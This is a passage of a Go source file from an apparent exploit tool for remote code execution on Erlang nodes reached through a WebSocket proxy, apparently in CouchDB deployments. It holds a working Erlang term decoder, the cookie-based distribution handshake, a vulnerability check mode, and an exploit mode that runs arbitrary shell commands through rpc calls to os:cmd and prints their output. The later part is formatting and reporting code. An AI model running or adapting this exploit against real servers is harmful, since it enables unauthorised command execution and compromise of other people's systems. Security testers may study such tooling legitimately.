			}
			vals = append(vals, v)
			off = next
		}
		return vals, off, nil

	case 108:
		if err := etfNeed(data, off, 4); err != nil {
			return nil, off, err
		}
		n := binary.BigEndian.Uint32(data[off:])
		off += 4
		if n > 1<<20 {
			return nil, off, fmt.Errorf("etf: list length too large: %d", n)
		}
		vals := make([]any, 0, n)
		for i := uint32(0); i < n; i++ {
			v, next, err := decodeETF(data, off)
			if err != nil {
				return nil, off, err
			}
			vals = append(vals, v)
			off = next
		}
		tail, next, err := decodeETF(data, off)
		if err != nil {
			return nil, off, err
		}
		off = next
		if tl, ok := tail.([]any); !ok || len(tl) != 0 {
			vals = append(vals, tail)
		}
		return vals, off, nil

	case 103:
		node, next, err := decodeETF(data, off)
		if err != nil {
			return nil, off, err
		}
		off = next
		if err := etfNeed(data, off, 9); err != nil {
			return nil, off, err
		}
		pid := ErlPID{
			Node:     fmt.Sprint(node),
			Ident:    binary.BigEndian.Uint32(data[off:]),
			Serial:   binary.BigEndian.Uint32(data[off+4:]),
			Creation: uint32(data[off+8]),
		}
		return pid, off + 9, nil

	case 88:
		node, next, err := decodeETF(data, off)
		if err != nil {
			return nil, off, err
		}
		off = next
		if err := etfNeed(data, off, 12); err != nil {
			return nil, off, err
		}
		pid := ErlPID{
			Node:     fmt.Sprint(node),
			Ident:    binary.BigEndian.Uint32(data[off:]),
			Serial:   binary.BigEndian.Uint32(data[off+4:]),
			Creation: binary.BigEndian.Uint32(data[off+8:]),
		}
		return pid, off + 12, nil

	case 101:
		node, next, err := decodeETF(data, off)
		if err != nil {
			return nil, off, err
		}
		off = next
		if err := etfNeed(data, off, 5); err != nil {
			return nil, off, err
		}
		ref := []any{"reference", node, int64(binary.BigEndian.Uint32(data[off:])), int64(data[off+4])}
		return ref, off + 5, nil

	case 90:
		if err := etfNeed(data, off, 2); err != nil {
			return nil, off, err
		}
		n := int(binary.BigEndian.Uint16(data[off:]))
		off += 2
		node, next, err := decodeETF(data, off)
		if err != nil {
			return nil, off, err
		}
		off = next
		if err := etfNeed(data, off, 4); err != nil {
			return nil, off, err
		}
		creation := binary.BigEndian.Uint32(data[off:])
		off += 4
		if err := etfNeed(data, off, n*4); err != nil {
			return nil, off, err
		}
		ids := make([]any, 0, n)
		for i := 0; i < n; i++ {
			ids = append(ids, int64(binary.BigEndian.Uint32(data[off:])))
			off += 4
		}
		return []any{"reference", node, creation, ids}, off, nil

	case 110:
		if err := etfNeed(data, off, 2); err != nil {
			return nil, off, err
		}
		n := int(data[off])
		sign := int64(data[off+1])
		off += 2
		if err := etfNeed(data, off, n); err != nil {
			return nil, off, err
		}
		raw := append([]byte(nil), data[off:off+n]...)
		return []any{"bignum", sign, raw}, off + n, nil

	case 116:
		if err := etfNeed(data, off, 4); err != nil {
			return nil, off, err
		}
		n := binary.BigEndian.Uint32(data[off:])
		off += 4
		if n > 1<<20 {
			return nil, off, fmt.Errorf("etf: map size too large: %d", n)
		}
		m := make(map[string]any, n)
		for i := uint32(0); i < n; i++ {
			k, next, err := decodeETF(data, off)
			if err != nil {
				return nil, off, err
			}
			v, next2, err := decodeETF(data, next)
			if err != nil {
				return nil, next, err
			}
			m[fmt.Sprint(k)] = v
			off = next2
		}
		return m, off, nil

	default:
		return nil, off, fmt.Errorf("etf: unsupported tag %d at offset %d", tag, off-1)
	}
}

func formatTerm(v any) string {
	switch x := v.(type) {
	case nil:
		return "nil"
	case []byte:
		return string(x)
	case string:
		return x
	case []any:
		parts := make([]string, 0, len(x))
		for _, it := range x {
			parts = append(parts, formatTerm(it))
		}
		return "{" + strings.Join(parts, ", ") + "}"
	case ErlPID:
		return fmt.Sprintf("#Pid<%s.%d.%d>", x.Node, x.Ident, x.Serial)
	default:
		return fmt.Sprint(x)
	}
}

func termToInt(v any) int64 {
	if i, ok := v.(int64); ok {
		return i
	}
	return -1
}

func (e *ErlSession) sendHS(payload []byte) error {
	if len(payload) > 65535 {
		return fmt.Errorf("erlang: handshake packet too large: %d", len(payload))
	}
	pkt := make([]byte, 0, 2+len(payload))
	pkt = binary.BigEndian.AppendUint16(pkt, uint16(len(payload)))
	pkt = append(pkt, payload...)
	return e.tr.SendRaw(pkt)
}

func (e *ErlSession) recvHS() ([]byte, error) {
	hdr, err := e.tr.RecvExact(2)
	if err != nil {
		return nil, err
	}
	n := int(binary.BigEndian.Uint16(hdr))
	return e.tr.RecvExact(n)
}

func (e *ErlSession) sendDist(payload []byte) error {
	pkt := make([]byte, 0, 4+len(payload))
	pkt = binary.BigEndian.AppendUint32(pkt, uint32(len(payload)))
	pkt = append(pkt, payload...)
	return e.tr.SendRaw(pkt)
}

func (e *ErlSession) recvDist() ([]byte, error) {
	hdr, err := e.tr.RecvExact(4)
	if err != nil {
		return nil, err
	}
	n := binary.BigEndian.Uint32(hdr)
	if n == 0 {
		return []byte{}, nil
	}
	if n > maxWSPayload {
		return nil, fmt.Errorf("erlang: distribution packet too large: %d", n)
	}
	return e.tr.RecvExact(int(n))
}

func parseChallenge(payload []byte) (flags uint64, challenge uint32, creation uint32, name string, err error) {
	if len(payload) == 0 {
		return 0, 0, 0, "", errors.New("erlang: empty challenge packet")
	}
	switch payload[0] {
	case 'N':
		if len(payload) < 19 {
			return 0, 0, 0, "", errors.New("erlang: short new-style challenge packet")
		}
		flags = binary.BigEndian.Uint64(payload[1:9])
		challenge = binary.BigEndian.Uint32(payload[9:13])
		creation = binary.BigEndian.Uint32(payload[13:17])
		nameLen := int(binary.BigEndian.Uint16(payload[17:19]))
		if len(payload) < 19+nameLen {
			return 0, 0, 0, "", errors.New("erlang: truncated node name in challenge")
		}
		name = string(payload[19 : 19+nameLen])
		return flags, challenge, creation, name, nil
	case 'n':
		if len(payload) < 11 {
			return 0, 0, 0, "", errors.New("erlang: short old-style challenge packet")
		}
		flags = uint64(binary.BigEndian.Uint32(payload[3:7]))
		challenge = binary.BigEndian.Uint32(payload[7:11])
		name = string(payload[11:])
		return flags, challenge, 0, name, nil
	default:
		return 0, 0, 0, "", fmt.Errorf("erlang: unexpected challenge tag %q", payload[0])
	}
}

func randomUint32() (uint32, error) {
	var b [4]byte
	if _, err := rand.Read(b[:]); err != nil {
		return 0, err
	}
	return binary.BigEndian.Uint32(b[:]), nil
}

func (e *ErlSession) sendName() error {
	name := []byte(e.nodeName)
	if len(name) > 65535 {
		return errors.New("erlang: node name too long")
	}
	pkt := []byte{'N'}
	pkt = binary.BigEndian.AppendUint64(pkt, distFlags)
	pkt = binary.BigEndian.AppendUint32(pkt, 0)
	pkt = binary.BigEndian.AppendUint16(pkt, uint16(len(name)))
	pkt = append(pkt, name...)
	return e.sendHS(pkt)
}

func (e *ErlSession) readStatus() (string, error) {
	status, err := e.recvHS()
	if err != nil {
		return "", err
	}
	if len(status) == 0 || status[0] != 's' {
		return "", fmt.Errorf("erlang: unexpected status packet: %x", status)
	}
	text := string(status[1:])
	if text != "ok" && text != "ok_simultaneous" {
		return text, fmt.Errorf("erlang: connection rejected: %q", text)
	}
	return text, nil
}

func (e *ErlSession) readChallenge() error {
	chal, err := e.recvHS()
	if err != nil {
		return err
	}
	flags, _, creation, peer, err := parseChallenge(chal)
	if err != nil {
		return err
	}
	e.PeerFlags = flags
	e.PeerCreation = creation
	e.PeerName = peer
	return nil
}

func (e *ErlSession) probeNode() error {
	if err := e.sendName(); err != nil {
		return err
	}
	if _, err := e.readStatus(); err != nil {
		return err
	}
	_ = e.readChallenge()
	return nil
}

func (e *ErlSession) handshake() error {
	if err := e.sendName(); err != nil {
		return err
	}
	if _, err := e.readStatus(); err != nil {
		return err
	}
	chal, err := e.recvHS()
	if err != nil {
		return err
	}
	flags, peerChallenge, creation, peer, err := parseChallenge(chal)
	if err != nil {
		return err
	}
	e.PeerFlags = flags
	e.PeerCreation = creation
	e.PeerName = peer

	myChallenge, err := randomUint32()
	if err != nil {
		return err
	}
	digest := md5.Sum([]byte(e.cookie + strconv.FormatUint(uint64(peerChallenge), 10)))
	reply := []byte{'r'}
	reply = binary.BigEndian.AppendUint32(reply, myChallenge)
	reply = append(reply, digest[:]...)
	if err := e.sendHS(reply); err != nil {
		return err
	}

	ack, err := e.recvHS()
	if err != nil {
		return fmt.Errorf("%w (%v)", errCookieAuth, err)
	}
	if len(ack) != 17 || ack[0] != 'a' {
		return fmt.Errorf("erlang: unexpected acknowledgement: %x", ack)
	}
	want := md5.Sum([]byte(e.cookie + strconv.FormatUint(uint64(myChallenge), 10)))
	if !bytes.Equal(ack[1:], want[:]) {
		return errCookieAuth
	}
	return nil
}

func (e *ErlSession) rpc(module, function string, args ...[]byte) (any, error) {
	senderPid := etfPid(e.nodeName, 1, 0, 0)
	control := etfTuple(
		etfSmallInt(6),
		senderPid,
		etfAtom("nocookie"),
		etfAtom("rex"),
	)
	request := etfTuple(
		senderPid,
		etfTuple(
			etfAtom("call"),
			etfAtom(module),
			etfAtom(function),
			etfList(args...),
			etfAtom("user"),
		),
	)

	payload := []byte{112, etfVersion}
	payload = append(payload, control...)
	payload = append(payload, etfVersion)
	payload = append(payload, request...)
	if err := e.sendDist(payload); err != nil {
		return nil, err
	}

	for i := 0; i < 64; i++ {
		packet, err := e.recvDist()
		if err != nil {
			return nil, err
		}
		if len(packet) == 0 {
			continue
		}
		if packet[0] != 112 {
			return nil, fmt.Errorf("erlang: unexpected distribution packet type %d", packet[0])
		}
		controlTerm, off, err := decodeETF(packet, 1)
		if err != nil {
			return nil, err
		}
		messageTerm, _, err := decodeETF(packet, off)
		if err != nil {
			return nil, err
		}
		ctrl, ok := controlTerm.([]any)
		if !ok || len(ctrl) == 0 || termToInt(ctrl[0]) != 2 {
			continue
		}
		msg, ok := messageTerm.([]any)
		if !ok || len(msg) != 2 {
			continue
		}
		if name, ok := msg[0].(string); ok && name == "rex" {
			return msg[1], nil
		}
	}
	return nil, errors.New("erlang: no rex reply received")
}

// ---------------------------------------------------------------------------
// Check mode

func (r *Runner) checkTarget(t Target) Result {
	res := Result{Target: t.Addr()}
	surfaces := r.buildSurfaces(t)

	connected := false
	var lastErr error
	lastDetail := ""

	for _, s := range surfaces {
		if r.ctx.Err() != nil {
			break
		}
		tr, err := r.openTunnel(s.t, s.path, r.opt.InnerPort)
		if err != nil {
			var he *wsHTTPError
			if errors.As(err, &he) {
				connected = true
				lastDetail = fmt.Sprintf("wsproxy HTTP %d", he.Status)
				continue
			}
			lastErr = err
			continue
		}
		connected = true

		es := newErlSession(tr, r.opt.Cookie, r.opt.NodeName)
		probeErr := es.probeNode()
		tr.Close()
		if probeErr == nil {
			res.Status = "VULNERABLE"
			res.Surface = s.label
			res.Node = es.PeerName
			if es.PeerFlags != 0 {
				res.PeerFlags = fmt.Sprintf("0x%x", es.PeerFlags)
			}
			res.PeerCreation = es.PeerCreation
			return res
		}
		lastDetail = "wsproxy upgraded, " + snippet(probeErr.Error(), 160)
	}

	if r.ctx.Err() != nil {
		res.Status = "ERROR"
		res.Error = "interrupted"
		return res
	}
	if !connected {
		res.Status = "ERROR"
		if lastErr != nil {
			res.Error = snippet(lastErr.Error(), 300)
		} else {
			res.Error = "no response"
		}
		return res
	}
	res.Status = "NOT_VULNERABLE"
	res.Detail = lastDetail
	return res
}

// ---------------------------------------------------------------------------
// Exploit mode and single-command execution

type targetSession struct {
	r     *Runner
	t     Target
	path  string
	label string
	tr    *WSTransport
	erl   *ErlSession
}

func (ts *targetSession) close() {
	if ts != nil && ts.tr != nil {
		ts.tr.Close()
	}
}

func (r *Runner) exploitTarget(t Target) (Result, *targetSession) {
	res := Result{Target: t.Addr(), Command: r.opt.Cmd}
	surfaces := r.buildSurfaces(t)

	connected := false
	sawErlang := false
	authFailed := false
	var lastErr error
	lastDetail := ""

	for _, s := range surfaces {
		if r.ctx.Err() != nil {
			break
		}
		tr, err := r.openTunnel(s.t, s.path, r.opt.InnerPort)
		if err != nil {
			var he *wsHTTPError
			if errors.As(err, &he) {
				connected = true
				if !authFailed {
					lastDetail = fmt.Sprintf("wsproxy HTTP %d", he.Status)
				}
				continue
			}
			lastErr = err
			continue
		}
		connected = true

		es := newErlSession(tr, r.opt.Cookie, r.opt.NodeName)
		if err := es.handshake(); err != nil {
			tr.Close()
			if errors.Is(err, errCookieAuth) {
				sawErlang = true
				authFailed = true
				lastDetail = "erlang node reached, cookie rejected"
			} else if !authFailed {
				lastDetail = "erlang handshake: " + snippet(err.Error(), 160)
			}
			continue
		}
		sawErlang = true

		nodeReply, err := es.rpc("erlang", "node")
		if err != nil {
			tr.Close()
			lastDetail = "erlang authenticated, rpc failed: " + snippet(err.Error(), 160)
			continue
		}
		node := formatTerm(nodeReply)
		if node == "" {
			tr.Close()
			lastDetail = "erlang node returned an empty name"
			continue
		}

		res.Status = "EXPLOITED"
		res.Surface = s.label
		res.Node = node
		if es.PeerFlags != 0 {
			res.PeerFlags = fmt.Sprintf("0x%x", es.PeerFlags)
		}
		res.PeerCreation = es.PeerCreation

		ts := &targetSession{r: r, t: s.t, path: s.path, label: s.label, tr: tr, erl: es}
		if r.opt.Cmd != "" {
			out, err := ts.exec(r.opt.Cmd)
			if err != nil {
				res.Status = "PARTIAL"
				res.Error = "cmd: " + snippet(err.Error(), 200)
			} else {
				res.CommandOutput = out
			}
		}
		return res, ts
	}

	if r.ctx.Err() != nil && !connected {
		res.Status = "ERROR"
		res.Error = "interrupted"
		return res, nil
	}
	if !connected {
		res.Status = "ERROR"
		if lastErr != nil {
			res.Error = snippet(lastErr.Error(), 300)
		} else {
			res.Error = "no response"
		}
		return res, nil
	}
	if sawErlang || authFailed {
		res.Status = "PARTIAL"
		res.Detail = lastDetail
		if res.Detail == "" {
			res.Detail = "wsproxy reached Erlang, RCE not confirmed"
		}
		return res, nil
	}
	res.Status = "NOT_VULNERABLE"
	res.Detail = lastDetail
	return res, nil
}

// exec runs one command via os:cmd/1 through rex in the couchdb context.
func (ts *targetSession) exec(cmd string) (string, error) {
	arg, err := etfString(cmd)
	if err != nil {
		return "", err
	}
	reply, err := ts.erl.rpc("os", "cmd", arg)
	if err != nil {
		return "", err
	}
	return formatTerm(reply), nil
}

// ---------------------------------------------------------------------------
// Output

type palette struct {
	reset, bold, dim, red, green, yellow, cyan string
}

func colorEnabled(noColor bool) bool {
	if noColor || os.Getenv("NO_COLOR") != "" {
		return false
	}
	fi, err := os.Stdout.Stat()
	if err != nil || fi.Mode()&os.ModeCharDevice == 0 {
		return false
	}
	if runtime.GOOS == "windows" {
		return os.Getenv("WT_SESSION") != "" || os.Getenv("TERM") != "" ||
			os.Getenv("ConEmuANSI") == "ON" || os.Getenv("ANSICON") != ""
	}
	return true
}

func newPalette(noColor bool) palette {
	if noColor {
		return palette{}
	}
	return palette{
		reset:  "\033[0m",
		bold:   "\033[1m",
		dim:    "\033[2m",
		red:    "\033[31m",
		green:  "\033[32m",
		yellow: "\033[33m",
		cyan:   "\033[36m",
	}
}

// sanitizeTerminal strips control characters from remote-supplied text.
func sanitizeTerminal(s string) string {
	return strings.Map(func(r rune) rune {
		if r == '\n' || r == '\r' || r == '\t' {
			return ' '
		}
		if r < 0x20 || r == 0x7f {
			return -1
		}
		return r
	}, s)
}

// snippet strips control characters and truncates long values for one-line
// terminal output.
func snippet(s string, max int) string {
	s = sanitizeTerminal(s)
	s = strings.Join(strings.Fields(s), " ")
	if len(s) > max {
		s = s[:max] + "..."
	}
	return s
}

// formatOutputBlock normalizes line endings, removes control characters except
// tabs and indents every line with prefix.
func formatOutputBlock(s, prefix string) string {
	s = strings.ReplaceAll(s, "\r\n", "\n")
	s = strings.ReplaceAll(s, "\r", "\n")
	s = strings.TrimRight(s, "\n")
	var b strings.Builder
	for _, ln := range strings.Split(s, "\n") {
		ln = strings.Map(func(r rune) rune {
			if r == '\t' || (r >= 0x20 && r != 0x7f) {
				return r
			}
			return -1
		}, ln)
		b.WriteString(prefix + ln + "\n")
	}
	return b.String()
}

func formatLine(pal palette, res Result) string {
	tag, color := "?", pal.cyan
	switch res.Status {
	case "VULNERABLE", "EXPLOITED":
		tag, color = "+", pal.green
	case "PARTIAL":
		tag, color = "!", pal.yellow
	case "NOT_VULNERABLE":
		tag, color = "-", pal.dim
	case "ERROR":
		tag, color = "!", pal.red
	}
	target := res.Target
	if len(target) < 24 {
		target += strings.Repeat(" ", 24-len(target))
	}
	targetColor := ""
	if res.Status == "VULNERABLE" || res.Status == "EXPLOITED" {
		targetColor = pal.bold + pal.green
	}
	var b strings.Builder
	fmt.Fprintf(&b, "%s[%s]%s %s%s%s %s%s%s", pal.bold, tag, pal.reset, targetColor, target, pal.reset, color, res.Status, pal.reset)
	add := func(k, v string) {
		if v == "" {
			return
		}
		fmt.Fprintf(&b, " %s%s=%s%s%s%s", pal.dim, k, pal.reset, pal.cyan, snippet(v, 220), pal.reset)
	}
	add("surface", res.Surface)
	add("node", res.Node)
	if res.PeerFlags != "" {
		add("flags", res.PeerFlags)
	}
	add("detail", res.Detail)
	add("error", res.Error)
	return b.String()
}

// writeResultTxt renders the result as readable key: value lines.
func writeResultTxt(res Result) string {
	var b strings.Builder
	line := func(k, v string) {
		if v == "" {
			return
		}
		fmt.Fprintf(&b, "%-15s %s\n", k+":", strings.TrimSpace(sanitizeTerminal(v)))
	}
	line("target", res.Target)
	line("status", res.Status)
	line("surface", res.Surface)
	line("node", res.Node)
	line("peer_flags", res.PeerFlags)
	if res.PeerCreation != 0 {
		line("peer_creation", strconv.FormatUint(uint64(res.PeerCreation), 10))
	}
	line("command", res.Command)
	if res.CommandOutput != "" {
		fmt.Fprintf(&b, "%-15s\n%s", "command_output:", formatOutputBlock(res.CommandOutput, "  "))
	}
	line("detail", res.Detail)
	line("error", res.Error)
	line("elapsed_ms", strconv.FormatInt(res.ElapsedMs, 10))
	return b.String()
}

// report prints the single result, writes it to -o when asked, and prints the
// summary line.
func report(opt Options, pal palette, res Result) error {
	fmt.Println(formatLine(pal, res))
	if res.Node != "" || res.PeerFlags != "" {
		line := sanitizeTerminal(res.Node)
		if res.PeerFlags != "" {
			line += " flags=" + res.PeerFlags
		}
		if res.PeerCreation != 0 {
			line += fmt.Sprintf(" creation=%d", res.PeerCreation)
		}
		fmt.Printf("      %serlang%s %s\n", pal.dim, pal.reset, strings.TrimSpace(line))
	}
	if res.Command != "" {
		fmt.Printf("      %scmd%s %s\n", pal.dim, pal.reset, sanitizeTerminal(res.Command))
	}
	if res.CommandOutput != "" {
		fmt.Print(formatOutputBlock(res.CommandOutput, "      "))
	}
	if opt.Output != "" {
		if err := os.WriteFile(opt.Output, []byte(writeResultTxt(res)), 0o600); err != nil {
			return err
		}
		fmt.Printf("%s[*]%s result written to %s\n", pal.cyan, pal.reset, opt.Output)
	}
	fmt.Printf("\n%s-- summary --%s\n", pal.dim, pal.reset)
	if opt.Mode == "exploit" {
		fmt.Printf("  target=1  done=1  exploited=%d  partial=%d  not_vulnerable=%d  errors=%d  time=%.1fs\n",
			boolInt(res.Status == "EXPLOITED"), boolInt(res.Status == "PARTIAL"),
			boolInt(res.Status == "NOT_VULNERABLE"), boolInt(res.Status == "ERROR"),
			float64(res.ElapsedMs)/1000)
	} else {
		fmt.Printf("  target=1  done=1  vulnerable=%d  not_vulnerable=%d  errors=%d  time=%.1fs\n",
			boolInt(res.Status == "VULNERABLE"), boolInt(res.Status == "NOT_VULNERABLE"),
			boolInt(res.Status == "ERROR"), float64(res.ElapsedMs)/1000)
	}
	return nil
}

func boolInt(b bool) int {
	if b {
		return 1
	}
	return 0
}
